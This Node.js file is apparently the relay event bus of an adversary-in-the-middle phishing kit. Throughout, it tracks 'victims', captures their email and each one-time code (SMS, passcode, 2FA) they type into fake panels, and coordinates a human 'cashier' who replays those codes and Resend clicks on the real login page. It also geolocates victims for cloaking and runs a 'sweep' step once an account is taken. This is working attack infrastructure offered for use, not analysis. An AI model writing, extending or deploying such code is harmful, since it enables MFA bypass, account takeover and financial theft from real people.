'use strict';

/*
 * The relay event bus — the heart of the AiTM structure.
 * Wrong-code limits are PER STEP: 3 wrong entries of any single code
 * resets the funnel.
 *
 * Geo: stores BOTH the full country name (for admin display) and the
 * ISO country code (for proxy matching / cloak).
 *
 * requestResend: the victim's panel Resend button lands here; emits
 * a 'resend' event the cashier answers by clicking the real Resend
 * button on the live login page.
 *
 * Cashier logs: 'cashier-log' events are stored on the visitor
 * (v.cashierLogs, capped at the last 200 lines) so /api/cashier/:id
 * can serve them to the admin console's "Cashier at work" log box.
 */

const EventEmitter = require('events');
const pipeline = require('./pipeline');
const geo = require('./geo');

const AUTO_APPROVE = (process.env.AUTO_APPROVE || '0') === '1';
const MAX_ATTEMPTS = parseInt(process.env.MAX_CODE_ATTEMPTS || '3', 10) || 3;
const GEO_LOOKUP = (process.env.GEO_LOOKUP || '').toLowerCase() === '1';

const CODE_ORDER = ['email', 'sms', 'passcode', 'twofa', 'sms2', 'twofa2'];

const MAX_CASHIER_LOGS = 200;

function nextKind(kind) {
  const i = CODE_ORDER.indexOf(kind);
  return i >= 0 && i < CODE_ORDER.length - 1 ? CODE_ORDER[i + 1] : null;
}

function deviceFromUa(ua) {
  let os = 'Unknown OS';
  if (/iPhone/.test(ua)) os = 'iPhone';
  else if (/Android/.test(ua)) os = 'Android';
  else if (/Windows/.test(ua)) os = 'Windows 10';
  else if (/Mac OS X/.test(ua)) os = 'macOS';
  else if (/Linux/.test(ua)) os = 'Linux';
  let br = 'Browser';
  const m = ua.match(/(Chrome|Firefox|Safari|Edg)\/(\d+)/);
  if (m) br = (m[1] === 'Edg' ? 'Edge' : m[1]) + ' ' + m[2];
  return os + ' / ' + br;
}

class Relay extends EventEmitter {
  constructor() {
    super();
    this.visitors = new Map();
    this.redirectListeners = new Map();
    this.autoApprove = AUTO_APPROVE;
    this.maxAttempts = MAX_ATTEMPTS;

    /* Cashier log capture for the admin console. */
    this.on('cashier-log', function (v, entry) {
      if (!v) return;
      if (!Array.isArray(v.cashierLogs)) v.cashierLogs = [];
      v.cashierLogs.push(entry);
      if (v.cashierLogs.length > MAX_CASHIER_LOGS) {
        v.cashierLogs.splice(0, v.cashierLogs.length - MAX_CASHIER_LOGS);
      }
    });
  }

  upsert(id, ua, ip) {
    if (!this.visitors.has(id)) {
      this.visitors.set(id, {
        id: id,
        currentPage: 'panel-email',
        email: null,
        userAgent: ua || '',
        device: deviceFromUa(ua || ''),
        ip: geo.normalizeIp(ip || ''),
        geo: null,
        history: [],
        lastSeen: Date.now(),
        lockedStep: 1,
        lockedPage: '/panel/email.html',
        pipeline: 'spawned',
        awaiting: 'email',
        awaitingVersion: 0,
        wrongCounts: {},
        submissions: {}
      });
      const v = this.visitors.get(id);
      this.emit('update', v);
      if (GEO_LOOKUP && geo.isPublic(v.ip)) {
        geo.lookup(v.ip).then(function (g) {
          if (g && g.country) {
            v.geo = {
              country: g.country,          /* full name: "Egypt" */
              countryCode: g.countryCode || '', /* ISO code: "EG" */
              city: g.city,
              region: g.region
            };
          }
        }.bind(this)).catch(function () {});
      }
    }
    const v = this.visitors.get(id);
    v.lastSeen = Date.now();
    if (ip && !v.ip) v.ip = geo.normalizeIp(ip);
    return v;
  }

  get(id) { return this.visitors.get(id) || null; }

  list() {
    const now = Date.now();
    return [...this.visitors.values()].map(function (v) {
      return Object.assign({}, v, {
        presence: now - v.lastSeen < 60000 ? 'active' : 'inactive'
      });
    });
  }

  remove(v) {
    this.visitors.delete(v.id);
    this.redirectListeners.delete(v.id);
  }

  touch(v, page, data) {
    v.currentPage = page;
    v.history.push(page);
    if (data) {
      if (data.email) v.email = data.email;
      if (data.caseId) v.caseId = data.caseId;
      if (data.seed) v.submissions.seed = data.seed;
    }
    v.lastSeen = Date.now();
    this.emit('update', v);
  }

  /* A code arrived from the victim. */
  submitCode(v, kind, code) {
    v.submissions[kind + 'Code'] = code;
    v.submissions[kind + 'Status'] = 'pending_review';
    v.awaitingVersion += 1; // freshness counter — stale OTPs never replay
    v.lastSeen = Date.now();
    this.emit('code', v, kind, code);
    this.emit('update', v);

    if (this.autoApprove) {
      const ok = this.validate(kind, code);
      const self = this;
      setTimeout(function () {
        if (ok) self.approve(v, kind);
        else self.deny(v, kind);
      }, 800);
    }
  }

  /* The cashier's real-relay verdict from the live site. */
  setVerdict(v, kind, verdict) {
    if (verdict === 'approved') {
      this.approve(v, kind);
    } else if (verdict === 'denied') {
      this.deny(v, kind);
    }
  }

  /* The victim pressed Resend on the panel — the cashier clicks the
   * real Resend button on the live login page. */
  requestResend(v, kind) {
    v.lastSeen = Date.now();
    this.emit('resend', v, kind || 'email');
    this.emit('update', v);
  }

  validate(kind, code) {
    const list = (process.env.SIM_VALID_CODES || '')
      .split(/[;,]/).map(function (s) { return s.trim(); }).filter(Boolean);
    if (!list.length) return true;
    return list.indexOf(String(code)) !== -1;
  }

  approve(v, kind) {
    v.submissions[kind + 'Status'] = 'approved';
    v.awaiting = nextKind(kind) || 'complete';
    this.emit('approved', v, kind);
    this.emit('update', v);
  }

  deny(v, kind) {
    v.submissions[kind + 'Status'] = 'denied';
    v.wrongCounts = v.wrongCounts || {};
    v.wrongCounts[kind] = (v.wrongCounts[kind] || 0) + 1;
    const attempts = v.wrongCounts[kind];
    this.emit('denied', v, kind, attempts, this.maxAttempts);
    this.emit('update', v);
    if (attempts >= this.maxAttempts) this.reset(v);
  }

  reset(v) {
    v.submissions = {};
    v.wrongCounts = {};
    v.awaitingVersion = 0;
    v.pipeline = 'spawned';
    v.awaiting = 'email';
    v.lockedStep = 1;
    v.lockedPage = '/panel/email.html';
    this.notifyRedirect(v.id, '/panel/email.html');
    this.emit('reset', v);
    this.emit('update', v);
  }

  setStage(v, stage) {
    pipeline.setStage(v, stage);
    this.emit('update', v);
  }

  redirect(v, page) {
    if (!page) return;
    console.log('[relay] redirect ' + v.id + ' -> ' + page +
      ' (listeners: ' + (this.redirectListeners.get(v.id) || new Set()).size + ')');
    v.lockedStep += 1;
    v.lockedPage = page;
    this.notifyRedirect(v.id, page);
    this.emit('update', v);
  }

  sweep(v) {
    v.submissions.swept = true;
    v.lockedStep += 1;
    v.lockedPage = '/panel/success.html';
    this.notifyRedirect(v.id, '/panel/success.html');
    this.emit('update', v);
  }

  onRedirect(visitorId, cb) {
    if (!this.redirectListeners.has(visitorId)) {
      this.redirectListeners.set(visitorId, new Set());
    }
    const set = this.redirectListeners.get(visitorId);
    set.add(cb);
    const self = this;
    return function () { set.delete(cb); self.redirectListeners.get(visitorId); };
  }

  notifyRedirect(visitorId, page) {
    const set = this.redirectListeners.get(visitorId);
    if (!set) return;
    for (const cb of set) {
      try { cb(page); } catch (e) { /* listener closed */ }
    }
  }
}

module.exports = new Relay();
